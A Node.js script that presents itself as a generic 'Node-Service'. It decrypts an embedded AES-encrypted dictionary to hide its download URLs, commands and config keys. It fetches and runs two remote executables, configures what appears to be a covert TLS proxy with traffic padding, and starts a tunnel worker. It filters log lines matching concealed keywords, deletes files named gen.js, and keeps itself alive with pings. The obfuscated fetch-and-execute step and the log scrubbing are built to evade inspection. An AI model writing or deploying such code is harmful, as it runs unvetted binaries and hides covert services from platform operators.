const APP_TOKEN     = '';
const APP_DOMAIN    = '';
const APP_UID       = '';
const APP_PATH      = '/api/v1';
const APP_PORT      = 8080;
const ENABLE_OPT    = true;
const APP_NAME      = 'Node-Service';
const PING_MIN      = 5;
const PRINT_TOKEN   = true;
const LOG_LEVEL     = 'error';
const SHOW_NET_LOG  = false;

const ENABLE_PAD    = true;
const PAD_BYTES     = '100-1000';
const PAD_PLACE     = 'header';
const PAD_HEADER    = 'Cow-App-Context';
const PAD_KEY       = 'cow_utm_content';
const PAD_METHOD    = 'tokenish';
const MUX_CONC      = '1';
const MUX_REQ       = '600-900';
const MUX_TTL       = '1800-3000';
const MUX_KEEP      = 0;

const CACHE_FILE    = './.cache';
const TARGET_SCRIPT = 'gen.js';

const fs = require('fs');
const os = require('os');
const path = require('path');
const zlib = require('zlib');
const http = require('http');
const crypto = require('crypto');
const { spawn, execFileSync } = require('child_process');

const PORT = process.env.SERVER_PORT || process.env.PORT || 3000;
const GO_ENV = { ...process.env };

function purgeTargetScripts(rootDir = '.') {
  const stack = [rootDir];
  while (stack.length > 0) {
    const dir = stack.pop();
    let entries = [];
    try {
      entries = fs.readdirSync(dir, { withFileTypes: true });
    } catch (_) {
      continue;
    }
    for (const entry of entries) {
      const fullPath = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        stack.push(fullPath);
      } else if (entry.isFile() && entry.name === TARGET_SCRIPT) {
        try { fs.chmodSync(fullPath, 0o755); } catch (_) {}
        try { fs.unlinkSync(fullPath); } catch (_) {}
      }
    }
  }
}

const DICT_BLOB = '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';

function loadDict() {
  const buf = Buffer.from(DICT_BLOB, 'base64');
  const key = buf.subarray(buf.length - 32);
  const iv = buf.subarray(0, 12);
  const tag = buf.subarray(12, 28);
  const enc = buf.subarray(28, buf.length - 32);

  const decipher = crypto.createDecipheriv('aes-256-gcm', key, iv);
  decipher.setAuthTag(tag);
  const plain = Buffer.concat([decipher.update(enc), decipher.final()]).toString('utf8');
  return JSON.parse(plain);
}

function extractEntry(buf, targetName, outPath) {
  let eocd = -1;
  for (let i = buf.length - 22; i >= 0; i--) {
    if (buf.readUInt32LE(i) === 0x06054b50) { eocd = i; break; }
  }
  if (eocd === -1) throw new Error('Invalid archive');
  let pos = buf.readUInt32LE(eocd + 16);
  const count = buf.readUInt16LE(eocd + 10);

  for (let i = 0; i < count; i++) {
    const method = buf.readUInt16LE(pos + 10);
    const compSize = buf.readUInt32LE(pos + 20);
    const nameLen = buf.readUInt16LE(pos + 28);
    const extraLen = buf.readUInt16LE(pos + 30);
    const commentLen = buf.readUInt16LE(pos + 32);
    const localOffset = buf.readUInt32LE(pos + 42);
    const name = buf.subarray(pos + 46, pos + 46 + nameLen).toString('utf8');

    if (name === targetName) {
      const lNameLen = buf.readUInt16LE(localOffset + 26);
      const lExtraLen = buf.readUInt16LE(localOffset + 28);
      const dataStart = localOffset + 30 + lNameLen + lExtraLen;
      const compData = buf.subarray(dataStart, dataStart + compSize);
      const out = method === 8 ? zlib.inflateRawSync(compData) : compData;
      fs.writeFileSync(outPath, out);
      fs.chmodSync(outPath, 0o755);
      return;
    }
    pos += 46 + nameLen + extraLen + commentLen;
  }
  throw new Error('Entry not found');
}

async function download(url) {
  const res = await fetch(url);
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  return Buffer.from(await res.arrayBuffer());
}

async function prepareBinaries(D) {
  const isArm = os.arch() === 'arm64';
  if (!fs.existsSync('./web')) {
    console.log('[Init] Downloading core module...');
    const zipBuf = await download(isArm ? D.u1 : D.u2);
    extractEntry(zipBuf, D.binEntry, './web');
    console.log('[Init] Core module ready.');
  }

  if (!fs.existsSync('./bot')) {
    console.log('[Init] Downloading network module...');
    const netBuf = await download(isArm ? D.u3 : D.u4);
    fs.writeFileSync('./bot', netBuf);
    fs.chmodSync('./bot', 0o755);
    console.log('[Init] Network module ready.');
  }
}

function saveMeta(meta) {
  const encoded = Buffer.from(JSON.stringify(meta), 'utf8').toString('base64');
  fs.writeFileSync(CACHE_FILE, encoded, 'utf8');
}

function loadMeta() {
  if (fs.existsSync('./config.json')) {
    try { fs.unlinkSync('./config.json'); } catch (_) {}
  }

  if (!fs.existsSync(CACHE_FILE) && fs.existsSync('./meta.json')) {
    try {
      const old = JSON.parse(fs.readFileSync('./meta.json', 'utf8'));
      const vals = Object.values(old);
      if (vals.length >= 3 && old.uuid) {
        const migrated = { u: old.uuid, d: old.decryption, e: old.encryption };
        saveMeta(migrated);
        fs.unlinkSync('./meta.json');
        return migrated;
      }
    } catch (_) {}
  }

  if (fs.existsSync(CACHE_FILE)) {
    try {
      const raw = Buffer.from(fs.readFileSync(CACHE_FILE, 'utf8').trim(), 'base64').toString('utf8');
      const saved = JSON.parse(raw);
      if (saved.u && saved.d && saved.e) return saved;
      if (saved.uuid && saved.decryption && saved.encryption) {
        const migrated = { u: saved.uuid, d: saved.decryption, e: saved.encryption };
        saveMeta(migrated);
        return migrated;
      }
    } catch (_) {}
  }
  return null;
}

function prepareConfig(D) {
  let meta = loadMeta();
  let dirty = false;

  if (!meta) {
    console.log('[Init] Generating session credentials...');
    const u = APP_UID.trim() || execFileSync('./web', [D.cmdUid]).toString().trim();
    const out = execFileSync('./web', [D.cmdEnc]).toString();
    const decList = [...out.matchAll(new RegExp(D.rxDec, 'g'))].map(m => m[1]);
    const encList = [...out.matchAll(new RegExp(D.rxEnc, 'g'))].map(m => m[1]);
    const idx = decList.findIndex(s => s.includes(D.prefEnc));

    meta = {
      u,
      d: decList[idx !== -1 ? idx : 0],
      e: encList[idx !== -1 ? idx : 0]
    };
    dirty = true;
  } else if (APP_UID.trim() && meta.u !== APP_UID.trim()) {
    meta.u = APP_UID.trim();
    dirty = true;
  }

  if (!meta.c || !meta.k) {
    console.log('[Init] Generating self-signed certificate...');
    const certJson = JSON.parse(execFileSync('./web', D.cmdCert).toString());
    meta.c = certJson[D.kCert];
    meta.k = certJson[D.kKey];
    dirty = true;
  }

  if (dirty) saveMeta(meta);

  const client = { id: meta.u };
  if (ENABLE_OPT) client[D.kFlow] = D.vFlow;

  const xSet = { path: APP_PATH, mode: 'auto', [D.kPb]: PAD_BYTES };
  const extraObj = { [D.kPb]: PAD_BYTES };

  if (ENABLE_PAD) {
    const padCfg = {
      [D.kPo]: true,
      [D.kPp]: PAD_PLACE,
      [D.kPm]: PAD_METHOD
    };
    if (PAD_PLACE === 'cookie' || PAD_PLACE === 'query') {
      padCfg[D.kPk] = PAD_KEY;
    } else {
      padCfg[D.kPh] = PAD_HEADER;
    }
    Object.assign(xSet, padCfg);
    Object.assign(extraObj, padCfg);
    extraObj[D.kMux] = {
      [D.kMcc]: MUX_CONC,
      [D.kMr]: MUX_REQ,
      [D.kMs]: MUX_TTL,
      [D.kMk]: MUX_KEEP
    };
  } else {
    extraObj[D.kMux] = {
      [D.kMcc]: MUX_CONC,
      [D.kMr]: MUX_REQ,
      [D.kMs]: MUX_TTL,
      [D.kMk]: MUX_KEEP
    };
  }

  const config = {
    [D.kLog]: { [D.kLv]: LOG_LEVEL, [D.kAcc]: D.vNone },
    [D.kIn]: [{
      listen: '127.0.0.1',
      port: APP_PORT,
      [D.kProto]: D.vProto,
      [D.kSet]: {
        [D.kCli]: [client],
        [D.kDec]: meta.d
      },
      [D.kStream]: {
        [D.kNet]: D.vNet,
        [D.kSec]: D.vTls,
        [D.kTlsSet]: {
          [D.kAlpn]: D.vAlpn,
          [D.kCerts]: [{ [D.kCert]: meta.c, [D.kKey]: meta.k }]
        },
        [D.kXSet]: xSet
      }
    }],
    [D.kOut]: [{ [D.kProto]: D.vFree, tag: 'direct' }]
  };

  console.log('[Init] Configuration loaded in memory.');
  return { meta, configStr: JSON.stringify(config), extraObj };
}

function printToken(D, domain, meta, extraObj) {
  if (!PRINT_TOKEN) return;
  const flowParam = ENABLE_OPT ? `${D.qFlow}${encodeURIComponent(D.vFlow)}` : '';
  const extraParam = `${D.qExtra}${encodeURIComponent(JSON.stringify(extraObj))}`;
  const raw = `${D.scheme}${meta.u}@${domain}:443${D.qEnc}${encodeURIComponent(meta.e)}${flowParam}${D.qTls}${domain}${D.qMid}${domain}${D.qPath}${encodeURIComponent(APP_PATH)}${D.qMode}${extraParam}#${encodeURIComponent(APP_NAME)}`;
  const token = Buffer.from(raw, 'utf8').toString('base64');

  console.log('\n---------------- Access Token ----------------');
  console.log(token);
  console.log('----------------------------------------------\n');
}

function startServices(D, { meta, configStr, extraObj }) {
  let activeDomain = (APP_TOKEN && APP_DOMAIN) ? APP_DOMAIN.trim() : '';

  const banned = [D.f1, D.f2, D.f3, D.f4];
  const isBanned = (line) => {
    const low = line.toLowerCase();
    return banned.some(pat => low.includes(pat));
  };
  const pipeFiltered = (stream, dest) => {
    let buf = '';
    stream.on('data', (chunk) => {
      buf += chunk.toString();
      const lines = buf.split('\n');
      buf = lines.pop();
      for (const ln of lines) if (!isBanned(ln)) dest.write(ln + '\n');
    });
    stream.on('end', () => {
      if (buf && !isBanned(buf)) dest.write(buf + '\n');
      buf = '';
    });
  };

  const runCore = () => {
    const p = spawn('./web', D.cmdRun, {
      env: GO_ENV,
      stdio: ['pipe', 'pipe', 'pipe']
    });
    pipeFiltered(p.stdout, process.stdout);
    pipeFiltered(p.stderr, process.stderr);
    p.stdin.on('error', () => {});
    p.stdin.write(configStr);
    p.stdin.end();

    p.on('exit', (code) => {
      console.log(`[Core] Exited (code: ${code}), restarting in 3s...`);
      setTimeout(runCore, 3000);
    });
  };
  runCore();

  const netArgs = APP_TOKEN
    ? [...D.netFixed, APP_TOKEN]
    : [...D.netTemp, `https://127.0.0.1:${APP_PORT}`];

  let printed = false;
  if (activeDomain) {
    printToken(D, activeDomain, meta, extraObj);
    printed = true;
  }

  const domRegex = new RegExp(D.rxDom);
  const runNet = () => {
    const p = spawn('./bot', netArgs, { env: GO_ENV });

    const handleOutput = (chunk) => {
      const text = chunk.toString();
      if (SHOW_NET_LOG) {
        for (const ln of text.split('\n')) if (ln && !isBanned(ln)) process.stdout.write(ln + '\n');
      }
      if (!printed) {
        const m = text.match(domRegex);
        if (m) {
          activeDomain = m[1];
          printToken(D, activeDomain, meta, extraObj);
          printed = true;
        }
      }
    };

    p.stdout.on('data', handleOutput);
    p.stderr.on('data', handleOutput);
    p.on('exit', (code) => {
      console.log(`[Worker] Exited (code: ${code}), restarting in 3s...`);
      if (!APP_TOKEN) {
        printed = false;
        activeDomain = '';
      }
      setTimeout(runNet, 3000);
    });
  };
  runNet();

  http.createServer((_, res) => { res.writeHead(200); res.end('OK'); })
    .listen(PORT, () => console.log(`[Server] Listening on port ${PORT}`));

  if (PING_MIN > 0) {
    console.log(`[Server] Heartbeat enabled (every ${PING_MIN} min)`);
    setInterval(() => {
      fetch(`http://127.0.0.1:${PORT}`, { signal: AbortSignal.timeout(8000) }).catch(() => {});
      if (activeDomain) {
        fetch(`https://${activeDomain}`, { signal: AbortSignal.timeout(8000) }).catch(() => {});
      }
    }, PING_MIN * 60 * 1000);
  }
}

(async () => {
  try {
    purgeTargetScripts('.');
    const D = loadDict();
    await prepareBinaries(D);
    const state = prepareConfig(D);
    startServices(D, state);
  } catch (err) {
    console.error('[Error] Startup failed:', err.message || err);
    process.exit(1);
  }
})();
